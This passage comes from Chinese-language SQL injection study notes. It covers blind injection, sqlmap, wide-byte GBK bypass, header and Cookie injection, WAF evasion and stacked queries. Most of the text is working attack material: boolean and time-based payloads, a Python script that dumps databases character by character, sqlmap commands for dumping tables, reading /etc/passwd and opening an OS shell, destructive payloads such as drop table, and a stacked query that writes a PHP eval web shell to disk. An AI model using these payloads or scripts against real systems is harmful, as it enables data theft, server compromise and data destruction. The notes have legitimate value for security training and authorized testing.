| 写法 | 说明 |
| --- | --- |
| `and benchmark(10000000, md5('a'))` | 跑一千万次 md5，纯 CPU 拖时间，参数自己调 |
| `and (select count(*) from information_schema.columns a, information_schema.columns b)` | 笛卡尔积，行数越多越慢 |
| `and if(条件, benchmark(...), 0)` | 和 sleep 一个用法 |

#### 5. 时间盲注的坑

- 网络抖动：正常请求也可能慢一秒，延迟设大一点（3 秒以上），或者每步测两三次取多数
- 服务器超时：延迟不能超过 `max_execution_time` 或网关超时，否则请求直接断，被误判成“假”
- 缓存：同一个 URL 的第二次请求可能直接走缓存，根本没到数据库，记得带个随机参数 `&t=时间戳`

### 1.3.5 利用思路

下面都假设注入点是 `?id=1'`（字符型），数字型的把引号和 `--+` 去掉

#### 1. 判断库名长度

```text
?id=1' and length(database())=4 --+
```

页面正常 → 长度是 4；不正常 → 换个数字再试

也可以直接二分：

```text
?id=1' and length(database())>5 --+
```

#### 2. 判断库名

先确定第一个字符的码值范围，再对半砍：

```text
?id=1' and ascii(substr(database(),1,1))>100 --+
```

真 → 码值大于 100，假 → 小于等于 100，7 次左右能定一个字符

`test` 的首字符是 `t`，`ascii('t')` 是 116：

```text
?id=1' and ascii(substr(database(),1,1))=116 --+
?id=1' and substr(database(),1,4)='test' --+
```

猜到大概内容时，直接比对整个字符串比逐字符快得多

#### 3. 判断表名

```text
?id=1' and ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))>100 --+
```

`limit 0,1` 是第一张表，`limit 1,1` 是第二张

先确认一共有几张表：

```text
?id=1' and (select count(*) from information_schema.tables where table_schema=database())=3 --+
```

#### 4. 判断列名

```text
?id=1' and ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name='user' limit 0,1),1,1))>100 --+
```

先数字段：

```text
?id=1' and (select count(*) from information_schema.columns where table_schema=database() and table_name='user')=4 --+
```

#### 5. 爆数据

```text
?id=1' and ascii(substr((select password from user limit 0,1),1,1))>50 --+
```

一条一条往下读，用 `limit` 翻行

行数多的时候先用 `group_concat` 把一列拼起来，再按位置读，能省掉大量请求：

```text
?id=1' and ascii(substr((select group_concat(username,0x7e,password) from user),1,1))>50 --+
```

`0x7e` 是 `~`，一条记录一个 `~`，读出来按 `~` 和 `,` 切开就是表格

#### 6. 用脚本自动跑

手工一个字符要发七八个请求，一张表几千个字符根本做不完

写个脚本，二分法 + 递归读：

```python
import requests

URL = "http://target.com/index.php"
NEEDLE = "查询成功"        # 条件为真时页面里才会出现的内容

def is_true(payload):
    r = requests.get(URL, params={"id": payload}, timeout=5)
    return NEEDLE in r.text

def get_char(sql, pos):
    lo, hi = 0, 127                  # ASCII 范围
    while lo < hi:
        mid = (lo + hi) // 2
        if is_true(f"1' and ascii(substr(({sql}),{pos},1))>{mid} -- "):
            lo = mid + 1
        else:
            hi = mid
    return lo                        # 收敛到真实码值

def dump(sql, max_len=200):
    out = ""
    for pos in range(1, max_len + 1):
        code = get_char(sql, pos)
        if code == 0:                # substr 越界返回空串，ascii('') = 0
            break
        out += chr(code)
    return out

print(dump("select database()"))
print(dump("select group_concat(table_name) from information_schema.tables where table_schema=database()"))
```

几点说明：

- `NEEDLE` 要自己找，翻一下页面源码里的固定文案，选中一个“查询有结果才出现”的词
- `params` 会自动做 URL 编码，不用手动拼 `%27`
- payload 结尾写 `-- `（真空格），别写 `--+`：`requests` 会把 `+` 编码成 `%2B`，服务器解码出来还是加号，`--+` 就成不了注释；想用 `#` 也行，它会被编码成 `%23`
- 每字符 7 次请求，比线性猜（平均 60 多次）快一个量级
- 请求密了会被 WAF 拦，加个 `time.sleep(0.05)` 慢一点更稳
- 时间盲注只要改 `is_true`：把 `sleep(3)` 放进 payload，用 `time.time()` 量耗时

```python
import time

def is_true(payload):
    start = time.time()
    try:
        requests.get(URL, params={"id": payload}, timeout=10)
    except requests.exceptions.Timeout:
        return True
    return time.time() - start > 2.5
```

payload 换成 `1' and if(ascii(substr(({sql}),{pos},1))>{mid}, sleep(3), 0) -- ` 就行

## 1.4 SQLmap

前面全是手工，这一步交给工具

sqlmap 是开源的 SQL 注入检测与利用工具，能自动判断注入类型、挑注入技术、把数据拖出来

> 只对自己有授权的目标用

### 1.4.1 装和跑

sqlmap 是 Python 写的，装依赖后直接跑：

```bash
pip install sqlmap
sqlmap -u "http://target.com/index.php?id=1" --batch
```

也可以下源码包，用 `python sqlmap.py` 跑

第一次跑最简单的一条就够，它会告诉你：

- 参数有没有注入
- 是什么类型（布尔、报错、联合、堆叠、时间）
- 数据库类型和版本
- 当前库名、当前用户

常用参数：

| 参数 | 作用 |
| --- | --- |
| `-u` | 目标 URL |
| `--batch` | 全部用默认答案，不弹交互 |
| `--dbs` | 列出所有库 |
| `--tables` | 列出表 |
| `--columns` | 列出字段 |
| `--dump` | 导数据 |
| `-D` / `-T` / `-C` | 指定库 / 表 / 字段 |
| `--current-db` / `--current-user` | 当前库 / 当前用户 |
| `--dbms=mysql` | 直接指定数据库类型，省掉探测时间 |
| `--level` / `--risk` | 探测强度，默认 1 / 1 |
| `--technique` | 指定注入技术 |
| `--tamper` | 指定绕过脚本 |
| `--proxy` | 走代理，方便看流量 |

标准流程一条条来：

```bash
sqlmap -u "http://target.com/index.php?id=1" --batch --dbs
sqlmap -u "http://target.com/index.php?id=1" --batch -D test --tables
sqlmap -u "http://target.com/index.php?id=1" --batch -D test -T user --columns
sqlmap -u "http://target.com/index.php?id=1" --batch -D test -T user -C username,password --dump
```

也可以让它一路跑到底（库多的时候会跑很久）：

```bash
sqlmap -u "http://target.com/index.php?id=1" --batch --dump-all
```

### 1.4.2 POST、Cookie 和请求文件

```bash
# POST 表单
sqlmap -u "http://target.com/login.php" --data "username=admin&password=1" --batch

# 带 Cookie
sqlmap -u "http://target.com/index.php?id=1" --cookie "PHPSESSID=xxx" --batch

# 带自定义请求头（XFF 注入就是这种）
sqlmap -u "http://target.com/index.php?id=1" --headers "X-Forwarded-For: 1.1.1.1" --batch
```

最稳的是 `-r`：在 Burp 里把整个请求右键保存成文件，sqlmap 照原样重放，登录态、header、编码全都不用自己拼

```bash
sqlmap -r request.txt --batch
sqlmap -r request.txt -p "id" --batch          # 只测 id 这个参数
```

`request.txt` 就是 Burp 里 `Save item` 出来的原文：

```text
POST /login.php HTTP/1.1
Host: target.com
Cookie: PHPSESSID=xxx
Content-Type: application/x-www-form-urlencoded

username=admin&password=1
```

`--level` 和测哪些位置有关：

| level | 测什么 |
| --- | --- |
| 1（默认） | GET / POST 参数 |
| 2 | 加上 Cookie |
| 3 | 加上 User-Agent、Referer |
| 5 | 加上 Host 头 |

### 1.4.3 指定注入技术

| `--technique` 值 | 技术 |
| --- | --- |
| `B` | 布尔盲注 |
| `E` | 报错注入 |
| `U` | 联合查询 |
| `S` | 堆叠查询 |
| `T` | 时间盲注 |
| `Q` | 内联查询 |

```bash
sqlmap -u "..." --technique=BEU --batch
```

页面有回显就优先 `U`，报错回显就 `E`，什么都没有就 `BT`

联合查询通常最快，时间盲注最慢

### 1.4.4 调参

```bash
sqlmap -u "..." --batch --level=3 --risk=2 --threads=10 --time-sec=5
```

- `--threads` 盲注时提速明显，但调太高容易被 WAF 封 IP，10 左右比较稳
- `--time-sec` 时间盲注的延迟秒数，网络慢就调大（5~10）
- `--delay` 每个请求间隔，绕 WAF 时用
- `--random-agent` 随机 UA，配合 `--delay` 一起用
- `--dbms=mysql` 跳过指纹识别，少发一堆探测请求

### 1.4.5 绕 WAF

sqlmap 自带一堆 tamper 脚本，作用是把 payload 变形，绕过关键字匹配：

```bash
sqlmap -u "..." --batch --tamper=space2comment,randomcase
sqlmap -u "..." --tamper=versionedmorekeywords
sqlmap -u "..." --list-tampers
```

常用的几个：

| tamper | 作用 |
| --- | --- |
| `space2comment` | 空格换成 `/**/` |
| `randomcase` | 关键字随机大小写 |
| `versionedmorekeywords` | 关键字包进 `/*!50000 ... */` |
| `charencode` | 字符做 URL 编码 |
| `apostrophemask` | 单引号换成 `%EF%BC%87` |
| `between` | `>` `<` 换成 `not between` |
| `equaltolike` | `=` 换成 `like` |

tamper 叠得越多越慢，先加一两个试试，不行再往上加

WAF 拦得狠的时候，还有个土办法：手工把变形后的 payload 写进请求文件，再用 `-r` 让 sqlmap 照着跑

### 1.4.6 拿到权限之后

```bash
sqlmap -u "..." --is-dba                    # 当前用户是不是管理员
sqlmap -u "..." --users --passwords         # 拖用户表
sqlmap -u "..." --file-read="/etc/passwd"   # 读文件
sqlmap -u "..." --sql-shell                 # 交互式执行 SQL
sqlmap -u "..." --os-shell                  # 拿系统 shell
```

这几个动作动静大，`--os-shell` 还要看有没有 `FILE` 权限、`secure_file_priv` 放不放行，而且会直接写文件落地

能不能用，取决于授权范围

### 1.4.7 常见坑

| 现象 | 原因 |
| --- | --- |
| 提示 not injectable，手工却能打 | level 不够、参数名不对、页面有缓存、被 WAF 拦 |
| 之前测过，再跑结果变了 | 上次的会话缓存还在，加 `--flush-session` |
| 每次都报 token 错误 | 有 CSRF token，用 `--csrf-token=名字` 配合 `--csrf-url` |
| 布尔判断不稳 | 用 `--string="成功时才有的字"` 或 `--not-string` 手工指定特征 |
| 连接超时 | 走代理/证书问题，加 `--proxy=http://127.0.0.1:8080` 看流量 |

sqlmap 的会话和结果存在 `~/.sqlmap/output/`（Windows 是 `C:\Users\用户名\.sqlmap\output\`），想彻底清掉加 `--purge`

## 1.5 宽字节注入

### 1.5.1 介绍

宽字节注入是针对 GBK、GB2312、BIG5 这类多字节字符集的绕过手法

国内的老系统、一部分 CMS、还有 CTF 靶场里很常见，特征就是：你明明打了单引号，页面却像被转义了一样没反应

### 1.5.2 原理

应用一般会用 `addslashes()`、`mysql_real_escape_string()` 把单引号转义成 `\'`，这一招本身没错

问题出在字符集上

数据库连接字符集是 GBK 时，一个汉字占**两个字节**，而 GBK 的合法范围是：首字节 `0x81`~`0xFE`，尾字节 `0x40`~`0xFE`（不含 `0x7F`）

注意 `0x5C`（反斜杠）正好落在这个范围里

于是输入 `%df'` 的时候：

| 阶段 | 字节 |
| --- | --- |
| 用户输入 | `df 27` |
| `addslashes()` 之后 | `df 5c 27` |
| GBK 解析 | `df 5c` 是一个汉字 + `27` 一个单引号 |

`df 5c` 在 GBK 里就是「運」，反斜杠被当成汉字的一部分吃掉了，单引号就活了下来

本机验证：

```php
<?php
echo bin2hex("\xdf'");              // df27，原始输入
echo bin2hex(addslashes("\xdf'"));  // df5c27，转义后
echo iconv('GBK', 'UTF-8', "\xdf\x5c");  // 運，两个字节变成一个汉字
```

`df5c` 被解析成「運」之后，后面的 `27` 就是干干净净一个单引号，闭合、注入，全套照旧

### 1.5.3 利用前提

三个条件缺一不可：

1. 数据库/连接用了宽字符集，通常是 `SET NAMES gbk`、`character_set_client=gbk`，或者建表时用的 GBK
2. 输入被转义了，`addslashes()`、`magic_quotes_gpc`、`mysql_real_escape_string()` 都算
3. 转义函数不知道当前字符集（用 `set names` 改字符集，但客户端库还以为是默认的 utf8）

第 3 条最容易被忽略：`set names gbk` 只是告诉服务器“接下来按 gbk 解析”，客户端库并不知道，所以转义还是按默认字符集来，漏就漏在这儿

实测两种写法，转义出来的字节完全不一样：

| 写法 | 转义 `\xdf'` 得到的字节 | 结果 |
| --- | --- | --- |
| `$conn->query("set names gbk")` | `df 5c 27` | `df5c` 被吃成一个汉字，单引号逃出来 |
| `$conn->set_charset("gbk")` | `5c df 5c 27` | 在 `df` 前面又补了一个反斜杠，配对失败 |

```php
$conn->query("set names gbk");
echo $conn->character_set_name();                    // latin1，客户端库还以为自己是 latin1
echo bin2hex($conn->real_escape_string("\xdf'"));    // df5c27
```

所以看代码的时候，`set names` 和 `set_charset` 要分清楚：前者只改服务器，后者两边都改

### 1.5.4 攻击步骤

#### 1. 判断字符集

- 页面 `Content-Type` 里的 `charset=gbk` / `gb2312`
- 数据库版本、建表语句（`SHOW CREATE TABLE`）里的 `DEFAULT CHARSET=gbk`
- 页面里中文乱码、`?id=中文` 显示成问号
- 最直接：`?id=1%df'` 和 `?id=1'` 对比，前者如果让页面报错/变化，很可能就是宽字节

#### 2. 构造 payload

把普通 payload 里的 `'` 前面加上 `%df`：

```text
?id=1%df' and 1=1 --+
?id=1%df' and 1=2 --+
?id=1%df' union select 1,2,3,4 --+
?id=1%df' and updatexml(1,concat(0x7e,database()),1) --+
```

`%df` 不唯一，任何 `0x81`~`0xFE` 的字节都行，常见的是 `%df`、`%bf`、`%aa`、`%81`

#### 3. 后面的流程

宽字节只是解决了“单引号被转义”，后面的闭合、判断列数、联合查询、报错、盲注，全都和 1.1~1.3 一样

#### 4. 几个细节

- URL 里 `%df` 要原样发给服务器，用浏览器地址栏时直接写 `%df` 就行，别让它再编码成 `%25df`
- POST 表单里同理：`id=1%df'` 放进 body，服务端 `urldecode` 之后拿到 `df 27`，再被转义成 `df 5c 27`
- 应用如果先 `urldecode()` 再 `addslashes()`，那么输入 `%df%27` 和 `%df'` 效果一样
- 字符集是 utf8 / utf8mb4 时**无效**：utf8 的尾字节范围不收 `0x5C`，`df 5c` 不是合法字符，转义照常生效

## 1.6 其他位置注入

注入不一定在 URL 参数里，只要用户输入被拼进 SQL 的地方都算

### 1.6.1 XFF注入

很多应用会把访客 IP 记进数据库（访问日志、登录日志、IP 归属地、黑名单），而它拿 IP 的方式是读 `X-Forwarded-For` 请求头：

```php
$ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
$sql = "insert into log(ip, time) values('$ip', now())";
```

`X-Forwarded-For` 完全由客户端控制，于是就成了一条注入链

测试时先在 Burp 里改：

```text
X-Forwarded-For: 1.1.1.1'
```

页面报错或者 500，就说明这个值进了数据库

接着按场景构造一条报错 payload：

```text
X-Forwarded-For: 1.1.1.1' and updatexml(1,concat(0x7e,database()),1) and '1'='1
```

- `select` 场景（查 IP 归属地、黑名单比对）：`and` 直接生效，和普通注入一样
- `insert` 场景（写日志）：拼进去是 `values('1.1.1.1' and updatexml(...) and '1'='1', now())`，括号里本来就是表达式，函数照样执行、照样报错

两种场景都能先把库名报出来，后面的流程和 1.2 完全一样

不知道原句怎么闭合时，先试 `1.1.1.1'`（单引号）、`1.1.1.1' and '1'='1`（吃掉收尾引号），再看报错信息里漏出来的那句 SQL

同类请求头还有：

| 请求头 | 说明 |
| --- | --- |
| `X-Forwarded-For` | 最常见 |
| `X-Real-IP` | Nginx 常用 |
| `Client-IP` / `X-Client-IP` | 少数框架 |
| `True-Client-IP` | CDN 厂商 |
| `Forwarded` | 标准头，格式不一样 |

这些头在正常业务里也可能是“代理链”，应用取第一个、最后一个还是整串，结果都不同，逐个试

### 1.6.2 Cookie注入

Cookie 里的值被拼进 SQL 也很常见：记住登录状态、购物车、个性化推荐、最后一次访问的栏目

```php
$uid = $_COOKIE['uid'];
$sql = "select * from user where id=$uid";
```

直接在 Burp 里改 Cookie：

```text
Cookie: uid=1 and 1=1
Cookie: uid=1 and 1=2
Cookie: uid=1 union select 1,2,3,4 --+
Cookie: uid=1' and updatexml(1,concat(0x7e,database()),1) --+
```

几个注意点：

- Cookie 的值不要带 `;`（那是分隔符）和空格，必要时 URL 编码
- 带签名的 Cookie（`uid=1|签名`）先破签名再谈注入
- Base64 / 序列化过的 Cookie 要先解码，注入完再编码回去
- sqlmap 用 `--cookie "uid=1"` 或 `--level=2` 让它自己测

除了 Cookie，`User-Agent`、`Referer` 被记进日志表的场景也一样，sqlmap 的 `--level=3` 会顺带测这两个

## 1.7 SQL注入快速挖掘

前面讲的是“会了怎么打”，这一节是“怎么快速找”

### 1.7.1 手工三连

每个可疑参数先打三下，判断值不值得继续：

```text
?id=1'                      # 报错？→ 可能在拼 SQL
?id=1 and 1=1               # 和正常页面一样？
?id=1 and 1=2               # 和上一条不一样？→ 布尔盲注可用
?id=1 and sleep(3)          # 慢 3 秒？→ 时间盲注可用
```

三条里中一条，就按 1.1~1.3 往下打；三条全不中，换个参数

字符型的参数别忘了闭合和注释：

```text
?id=1' and 1=1 --+
```

### 1.7.2 找参数

注入点不只在 `?id=`：

- 表单：登录、注册、搜索、留言、筛选
- JSON body：`{"id":1,"page":1}`
- Cookie 和请求头
- 排序参数：`?sort=id`、`?order=desc`（这种一般没法参数化，最容易出问题）
- 分页参数：`?page=1`
- 路径段：`/user/1/detail`
- 批量操作：`?ids=1,2,3`

### 1.7.3 用 Burp 批量筛

打开 Intruder，把参数值设成变量，payload 用一份简单的注入字典：

```text
'
'
and 1=1--+
and 1=2--+
and sleep(3)--+
' and '1'='1
" and "1"="1
```

跑完按响应长度、状态码、耗时排序，变化明显的挑出来手工看

这样一轮能筛掉大部分没反应的参数

### 1.7.4 用 sqlmap 批量跑

```bash
# 单个请求文件
sqlmap -r request.txt --batch

# 多个目标
sqlmap -m targets.txt --batch --level=2 --risk=1
```

`targets.txt` 一行一个 URL，批量跑的时候加上 `--batch`、`--threads`，跑完看输出目录里的日志

### 1.7.5 代码审计时怎么找

审计不用一个个试，直接搜拼接点：

- `$_GET`、`$_POST`、`$_REQUEST`、`$_COOKIE`、`$_SERVER`
- `mysql_query` / `mysqli_query` / `PDO::query` / `exec`
- 框架里的 `whereRaw`、`DB::raw`、`query(`
- 字符串拼接进 SQL 的痕迹：`"... where id=$id"`、`"..." . $id`

看到参数直接进了字符串，基本就八九不离十

### 1.7.6 WAF 拦的时候怎么试

先试最简单的 `'`，报 403 就说明有 WAF，接着换：

```text
?id=1%27
?id=1%2527
?id=1' /*!50000and*/ 1=1 --+
?id=1 union/**/select/**/1,2,3,4 --+
?id=1 and 1=1%23
```

一点点加变形，观察哪一步被拦，能反推出 WAF 的规则大致长什么样

## 1.8 堆叠注入

### 1.8.1 什么是堆叠注入

堆叠注入就是用 `;` 把多条 SQL 语句串起来，一次性发给数据库执行：

```sql
select * from user where id=1; insert into user values(4,'hacker','123456','13000000000');
```

和联合查询的区别在于：`union` 只是把两个查询的结果拼起来，一次请求还是**一条**语句；堆叠是**多条**语句，可以做增删改、建表、写文件

### 1.8.2 前提

不是所有环境都能堆叠，取决于应用调用数据库的方式：

| 调用方式 | 能不能堆叠 |
| --- | --- |
| `mysqli_query()` | 不能，多语句直接语法错误 |
| `mysqli_multi_query()` | 能 |
| PDO 开着模拟预处理（默认 `ATTR_EMULATE_PREPARES=true`） | 能 |
| PDO 关掉模拟预处理（走真正的服务端预处理） | 不能 |
| `mysql_query()`（老扩展） | 不能 |

实测（PHP 7.3 + MySQL 5.7）：

```php
$conn->query("select 1; select 2");
// false，报 "You have an error in your SQL syntax ... near 'select 2'"

$conn->multi_query("select 1; select 2");
// true

$pdo->query("select 1; select 2");
// ok（模拟预处理打开时，整条字符串原样发给 MySQL）
```

所以堆叠注入能不能用，看的是**目标代码怎么连库**，不是数据库版本

### 1.8.3 基本用法

还是那张 user 表，注入点在 `?id=1`：

```text
?id=1; insert into user values(4,'hacker','123456','13000000000') --+
?id=1; update user set password='123' where id=2 --+
?id=1; delete from user where id=3 --+
?id=1; drop table orders --+
```

查数据当然也可以：

```text
?id=1; select * from user --+
```

不过页面一般只显示第一条语句的结果，所以“查”还是用 union 更顺手

堆叠的价值在“改”

### 1.8.4 写文件拿 shell

这是堆叠注入最值钱的用法：

```text
?id=1; select '<?php eval($_POST["cmd"]);?>' into outfile 'D:/phpstudy_pro/WWW/shell.php' --+
```

能成功需要同时满足：

- 当前数据库用户有 `FILE` 权限（`show grants` 里能看到）
- `secure_file_priv` 为空，或者刚好指向目标目录（`select @@secure_file_priv`）
- 目标目录可写，Web 服务能访问到

`into dumpfile` 和 `into outfile` 的区别：`dumpfile` 只写一行、不转义，适合写二进制马；`outfile` 会处理换行

### 1.8.5 检测是否存在

手工判断：

```text
?id=1; select 1 --+
```

页面正常看不出区别，那就换能留下痕迹的：

```text
?id=1; select sleep(3) --+
```

慢 3 秒 → 多条语句被执行了

或者用报错：

```text
?id=1; select updatexml(1,concat(0x7e,database()),1) --+
```

报错信息出来了，说明 `;` 后面的语句真的跑了

sqlmap 对应 `--technique=S`：

```bash
sqlmap -u "..." --batch --technique=S
```

### 1.8.6 坑

- `;` 在 URL 里会被某些服务器当参数分隔符（PHP 的 `arg_separator.input` 可以包含 `;`），必要时编码成 `%3B`
- 有些框架会把多条语句的返回值只取第一条，`select` 看起来“没反应”，别以为是没执行
- `insert` / `update` 执行成功页面也不会有变化，需要再查一次确认
- 写文件受 `secure_file_priv`、文件权限、`open_basedir` 多重限制，别只看 `FILE` 权限
- 堆叠是“一发出去就改数据”，生产环境上乱试很容易把站搞坏，测试前先确认授权和数据备份

## 1.9 小结

这篇笔记记了这些：

- 联合查询：先 `order by` 或 `union select` 数出列数，找到回显位，再用 `information_schema` 一层层查库、表、字段、数据
- 报错注入：页面能显示报错时用 `updatexml()`、`extractvalue()`、`floor()` 把数据塞进错误信息，一次最多带 32 个字符
- 盲注：布尔看页面差异，时间看 `sleep()` 延迟；核心是 `ascii(substr(...))` 二分，最后交给脚本
- sqlmap：`-u`/`-r` 定目标，`--dbs --tables --columns --dump` 拖数据，`--level/--risk/--tamper` 调强度
- 宽字节：GBK 连接配 `set names` 时，`%df'` 能把反斜杠吃成一个汉字，单引号逃出来
- 其他位置：XFF、Cookie、UA、Referer，只要进了 SQL 都能打
- 快速挖掘：`'` 看报错、`and 1=1/1=2` 看差异、`and sleep(3)` 看时间，再用 Intruder 或 sqlmap 批量筛
- 堆叠：`;` 串多条语句，能增删改和写文件，前提是代码用了 `multi_query` 或模拟预处理

按页面表现选技术：

| 页面情况 | 首选 | 见 |
| --- | --- | --- |
| 直接回显查询结果 | 联合查询 | 1.1 |
| 只显示数据库报错 | 报错注入 | 1.2 |
| 只有内容 / 长度差异 | 布尔盲注 | 1.3 |
| 什么差异都没有 | 时间盲注 | 1.3 |
| 支持多语句 | 堆叠注入 | 1.8 |
| 不想手工 | sqlmap | 1.4 |

后面还可以继续挖的方向：二次注入、`order by` 参数注入、`insert`/`update` 语句里的注入、JSON 和 GraphQL 接口的注入面，这篇先到这里